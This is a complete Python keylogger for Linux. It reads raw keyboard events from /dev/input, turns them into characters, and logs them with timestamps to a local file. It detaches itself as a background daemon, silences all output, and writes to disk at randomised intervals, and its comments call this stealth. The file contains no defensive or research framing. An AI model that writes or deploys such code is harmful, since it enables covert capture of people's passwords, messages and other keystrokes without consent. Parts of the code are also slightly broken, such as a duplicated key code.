#!/usr/bin/env python3
import os
import struct
import time
import sys
from datetime import datetime
import argparse

# Parse args for debug (no daemon)
parser = argparse.ArgumentParser()
parser.add_argument('--debug', action='store_true', help='Debug mode: no daemon, prints on')
args = parser.parse_args()

# Absolute logs dir – bulletproof against chdir
script_dir = os.path.dirname(os.path.abspath(__file__))
log_dir = os.path.join(script_dir, 'logs')
os.makedirs(log_dir, exist_ok=True)
log_file = os.path.join(log_dir, 'keylog.txt')

# Full EV_KEY map (kernel standard)
key_map = {
    2: '1', 3: '2', 4: '3', 5: '4', 6: '5', 7: '6', 8: '7', 9: '8', 10: '9', 11: '0',
    16: 'q', 17: 'w', 18: 'e', 19: 'r', 20: 't', 21: 'y', 22: 'u', 23: 'i', 24: 'o', 25: 'p',
    30: 'a', 31: 's', 32: 'd', 33: 'f', 34: 'g', 35: 'h', 36: 'j', 37: 'k', 38: 'l',
    44: 'z', 45: 'x', 46: 'c', 47: 'v', 48: 'b', 49: 'n', 50: 'm',
    1: '[ESC]', 14: '\b', 15: '\t', 28: '\n', 57: ' ', 58: '[CAPS]',
    12: '-', 13: '=', 39: ';', 40: "'", 41: '`', 50: ',', 51: '.', 52: '/',
    53: '[SPACE?]', 55: '[*]', 56: '[ALT]', 100: '[F1]',
}

shift_symbols = {
    '1': '!', '2': '@', '3': '#', '4': '$', '5': '%', '6': '^', '7': '&', '8': '*',
    '9': '(', '0': ')', '-': '_', '=': '+', '`': '~', '[': '{', ']': '}', '\\': '|',
    ',': '<', '.': '>', '/': '?', ';': ':', "'": '"'
}

shift_codes = [42, 54]  # L/R Shift

def daemonize():
    """Detach daemon – stealth mode"""
    if args.debug:
        return  # Skip in debug
    try:
        pid = os.fork()
        if pid > 0:
            sys.exit(0)
    except OSError:
        sys.exit(1)
    
    os.chdir('/')
    os.setsid()
    os.umask(0)
    
    try:
        pid = os.fork()
        if pid > 0:
            sys.exit(0)
    except OSError:
        sys.exit(1)
    
    # Redirect I/O silent
    null_fd = open(os.devnull, 'r')
    os.dup2(null_fd.fileno(), sys.stdin.fileno())
    null_fd.close()
    for fd in [sys.stdout, sys.stderr]:
        with open(os.devnull, 'a+') as devnull:
            os.dup2(devnull.fileno(), fd.fileno())

def find_keyboard_device():
    for i in range(32):
        event_path = f'/dev/input/event{i}'
        if os.path.exists(event_path):
            try:
                name_path = f'/sys/class/input/event{i}/device/name'
                with open(name_path, 'r') as f:
                    name = f.read().strip().lower()
                    if 'keyboard' in name or 'at translated' in name:
                        if args.debug:
                            print(f"Keyboard locked: {event_path} ({name})")
                        return event_path
            except (IOError, OSError):
                pass
    if args.debug:
        print("No keyboard! Hunt with evtest.")
    return None

def map_key(code, shifted=False):
    if code in key_map:
        char = key_map[code]
        if shifted and char in shift_symbols:
            return shift_symbols[char]
        elif shifted and char.islower():
            return char.upper()
        elif char == '[SHIFT]':
            return ''
        return char
    return f"[{code}]"

def dump_log(buffer):
    if buffer:
        log_content = ''.join(buffer)
        try:
            with open(log_file, 'a') as logf:
                timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                logf.write(f"\n--- Shadow log: {timestamp} ---\n{log_content}\n")
            if args.debug:
                print(f"Dumped {len(log_content)} chars to {log_file}")
        except IOError as e:
            if args.debug:
                print(f"Dump fail: {e}")
        buffer.clear()

# Daemonize if not debug
daemonize()

keyboard_path = find_keyboard_device()
if not keyboard_path:
    sys.exit(1)

keys_buffer = []
shift_pressed = False
last_dump = time.time()
dump_interval = 10 + (time.time() % 5)  # Random 10-15s jitter

if args.debug:
    print(f"Stealth active... Logs in {log_file}. Ctrl+C to bail.")

try:
    with open(keyboard_path, 'rb') as f:
        while True:
            event_data = f.read(24)
            if len(event_data) != 24:
                continue
            tv_sec, tv_usec, event_type, code, value = struct.unpack('llHHI', event_data)
            if event_type == 1:  # EV_KEY
                if code in shift_codes:
                    shift_pressed = (value == 1)
                elif value == 1:  # Key down
                    char = map_key(code, shift_pressed)
                    if char and char != '[SHIFT]':
                        keys_buffer.append(char)
                        if args.debug:
                            print(f"Hit: '{char}' (buffer: {len(keys_buffer)})")
            
            # Unexpected dump with jitter
            if time.time() - last_dump >= dump_interval and keys_buffer:
                dump_log(keys_buffer)
                last_dump = time.time()
                dump_interval = 10 + (time.time() % 5)  # Re-jitter

except KeyboardInterrupt:
    if args.debug:
        print("\nBailing! Final dump.")
    dump_log(keys_buffer)

dump_log(keys_buffer)  # Final haul
